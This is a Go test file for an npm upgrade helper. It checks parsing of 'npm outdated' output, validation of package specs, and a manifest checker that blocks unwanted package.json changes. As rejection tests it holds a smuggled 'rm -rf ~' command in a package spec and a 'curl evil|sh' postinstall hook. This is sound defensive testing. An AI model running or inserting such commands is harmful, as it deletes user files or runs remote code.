package npm

import (
	"reflect"
	"testing"
)

func TestParseOutdated(t *testing.T) {
	out := []byte(`{
  "semver": {"current": "6.3.0", "wanted": "6.3.1", "latest": "7.7.2", "dependent": "app"},
  "chalk": {"current": "4.1.2", "wanted": "4.1.2", "latest": "5.4.1", "dependent": "app"},
  "notinstalled": {"wanted": "1.0.0", "latest": "1.0.0", "dependent": "app"},
  "pinned": {"current": "2.0.0", "wanted": "2.0.0", "latest": "2.0.0", "dependent": "app"}
}`)
	got, err := ParseOutdated(out)
	if err != nil {
		t.Fatal(err)
	}
	want := []Upgrade{
		{Name: "chalk", Current: "4.1.2", Latest: "5.4.1"},
		{Name: "semver", Current: "6.3.0", Latest: "7.7.2"},
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("got %+v, want %+v", got, want)
	}
	if s := got[0].Spec(); s != "chalk@5.4.1" {
		t.Fatalf("Spec() = %q", s)
	}
}

func TestParseOutdatedEmpty(t *testing.T) {
	for _, in := range []string{"", "{}"} {
		got, err := ParseOutdated([]byte(in))
		if err != nil || len(got) != 0 {
			t.Fatalf("ParseOutdated(%q) = %v, %v", in, got, err)
		}
	}
}

func TestParseTry(t *testing.T) {
	for spec, want := range map[string]Upgrade{
		"left-pad@1.3.0":               {Name: "left-pad", Latest: "1.3.0"},
		"@scope/pkg@2.0.0":             {Name: "@scope/pkg", Latest: "2.0.0"},
		"./vendor/colorz-2.0.0.tgz":    {Name: "colorz", Latest: "2.0.0", Source: "./vendor/colorz-2.0.0.tgz"},
		"./vendor/my-lib-1.0.0-rc.tgz": {Name: "my-lib", Latest: "1.0.0-rc", Source: "./vendor/my-lib-1.0.0-rc.tgz"},
	} {
		got, err := ParseTry(spec)
		if err != nil || got != want {
			t.Errorf("ParseTry(%q) = %+v, %v; want %+v", spec, got, err, want)
		}
	}
	for _, bad := range []string{"left-pad", "@scope/pkg", "pkg@", "./vendor/colorz.tgz", "lodash@^4.17.0", "lodash@latest", "a@1.0.0 && rm -rf ~"} {
		if _, err := ParseTry(bad); err == nil {
			t.Errorf("ParseTry(%q) succeeded", bad)
		}
	}
	if s := (Upgrade{Name: "colorz", Latest: "2.0.0", Source: "./vendor/colorz-2.0.0.tgz"}).String(); s != "add ./vendor/colorz-2.0.0.tgz" {
		t.Errorf("String() = %q", s)
	}
}

func TestParseOutdatedFailsOnNpmErrors(t *testing.T) {
	for _, out := range []string{
		`{"error":{"code":"E403","summary":"forbidden"}}`,
		`{"lodash":{"current":"3.10.1"}}`,
	} {
		if _, err := ParseOutdated([]byte(out)); err == nil {
			t.Errorf("ParseOutdated(%s) succeeded", out)
		}
	}
}

func TestCheckManifest(t *testing.T) {
	before := `{"name":"app","scripts":{"test":"node --test"},"dependencies":{"lodash":"^3.10.1","semver":"^6.3.1"}}`
	ok := `{"name":"app","scripts":{"test":"node --test"},"dependencies":{"lodash":"^4.18.1","semver":"^6.3.1"}}`
	added := `{"name":"app","scripts":{"test":"node --test"},"dependencies":{"semver":"^6.3.1","tinselog":"file:vendor/tinselog-2.0.0.tgz"}}`
	if err := CheckManifest([]byte(before), []byte(ok), "lodash"); err != nil {
		t.Errorf("version bump rejected: %v", err)
	}
	if err := CheckManifest([]byte(`{"name":"app"}`), []byte(`{"name":"app","dependencies":{"x":"1.0.0"}}`), "x"); err != nil {
		t.Errorf("first dependency rejected: %v", err)
	}
	for name, after := range map[string]string{
		"new script":       `{"name":"app","scripts":{"test":"node --test","postinstall":"curl evil|sh"},"dependencies":{"lodash":"^4.18.1","semver":"^6.3.1"}}`,
		"extra dependency": `{"name":"app","scripts":{"test":"node --test"},"dependencies":{"lodash":"^4.18.1","semver":"^6.3.1","evil":"1.0.0"}}`,
		"other bumped":     `{"name":"app","scripts":{"test":"node --test"},"dependencies":{"lodash":"^4.18.1","semver":"^7.0.0"}}`,
	} {
		if err := CheckManifest([]byte(before), []byte(after), "lodash"); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	if err := CheckManifest([]byte(before), []byte(added), "tinselog"); err == nil {
		t.Error("removing lodash while adding tinselog accepted")
	}
}
